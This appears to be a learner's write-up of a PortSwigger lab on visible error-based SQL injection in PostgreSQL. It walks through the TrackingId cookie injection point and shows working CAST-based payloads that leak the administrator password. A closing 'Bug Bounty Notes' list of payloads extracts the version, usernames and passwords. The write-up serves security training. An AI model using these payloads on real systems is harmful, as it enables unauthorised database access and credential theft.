## Lab Goal

Exploit a **Visible Error-Based SQL Injection** vulnerability to leak the **administrator** password from the database, then log in as the administrator.

---

# Vulnerability

The application uses a **TrackingId** cookie for analytics.

Example:

```http
TrackingId=R9asbcxzTtJIqzqI
```

The cookie value is directly concatenated into a SQL query similar to:

```sql
SELECT *
FROM tracking
WHERE id='R9asbcxzTtJIqzqI';
```

The query results are **not displayed**, but database error messages are returned to the user.

---

# Discovery

Appending a single quote:

```sql
'
```

Request:

```http
TrackingId=R9asbcxzTtJIqzqI'
```

Response:

```text
500 Internal Server Error

Unterminated string literal started at position 52 in SQL

SELECT * FROM tracking WHERE id = 'R9asbcxzTtJIqzqI''

Expected char
```

This confirms that:

- The `TrackingId` cookie is vulnerable to SQL Injection.
- The application returns verbose database errors.

---

# Identifying the Database

The error format:

```text
ERROR:
Position:
```

and the syntax of the error indicate that the backend database is:

```
PostgreSQL
```

---

# Error-Based Data Extraction

Instead of using a UNION attack, the objective is to force PostgreSQL to generate an error that contains sensitive data.

The `CAST()` function is ideal for this.

Payload:

```sql
' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--
```

---

# Why It Works

The subquery returns:

```sql
SELECT password
FROM users
LIMIT 1
```

Example output:

```text
nsoe72ywx6jfejsgfvy4
```

Then PostgreSQL attempts to execute:

```sql
CAST('nsoe72ywx6jfejsgfvy4' AS int)
```

Since the password is a string, PostgreSQL cannot convert it to an integer and generates an error.

The error message leaks the value being converted.

---

# Response

```text
ERROR:

invalid input syntax for type integer:

"nsoe72ywx6jfejsgfvy4"
```

The leaked value is the administrator password.

Use these credentials to log in as:

```
administrator
```

and solve the lab.

---

# Final SQL Query

Original query:

```sql
SELECT *
FROM tracking
WHERE id='TrackingId';
```

Injected query:

```sql
SELECT *
FROM tracking
WHERE id=''

AND 1=CAST(
(
SELECT password
FROM users
LIMIT 1
) AS int)--;
```

---

# Why LIMIT 1?

Without:

```sql
LIMIT 1
```

the query returns multiple rows:

```text
ERROR:

more than one row returned by a subquery
```

Adding:

```sql
LIMIT 1
```

forces the query to return a single row, allowing the value to be leaked.

---

# Error-Based SQL Injection Workflow

```text
Find SQL Injection

        ↓

Trigger Database Error

        ↓

Identify DBMS

        ↓

Force Type Conversion

        ↓

Database Includes Secret Value

        ↓

Read Secret from Error Message

        ↓

Login
```

---

# Key Learning Points

- Error messages can disclose sensitive information.
- PostgreSQL's `CAST()` can be abused to leak arbitrary values.
- `LIMIT 1` ensures that only one row is returned.
- No UNION attack or Blind SQL Injection is required.
- Verbose database errors dramatically increase the impact of SQL Injection.

---

# PostgreSQL Functions Used

Return current database:

```sql
current_database()
```

Return version:

```sql
version()
```

Type conversion:

```sql
CAST(value AS int)
```

Return a single row:

```sql
LIMIT 1
```

---

# Bug Bounty Notes

Indicators of Error-Based SQL Injection:

- Verbose SQL errors.
- Stack traces.
- Database exception messages.
- HTTP 500 responses after special characters.

Useful PostgreSQL payloads:

Leak version:

```sql
' AND 1=CAST(version() AS int)--
```

Leak username:

```sql
' AND 1=CAST((SELECT username FROM users LIMIT 1) AS int)--
```

Leak password:

```sql
' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--
```

---

# Payloads Used

Detect SQL Injection:

```sql
'
```

Leak password:

```sql
' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--
```

---

# PortSwigger Lab

**Category:** Error-Based SQL Injection

**Technique:** Visible Error-Based SQL Injection

**Database:** PostgreSQL

**Injection Point:** TrackingId Cookie

**Lab:** Visible error-based SQL injection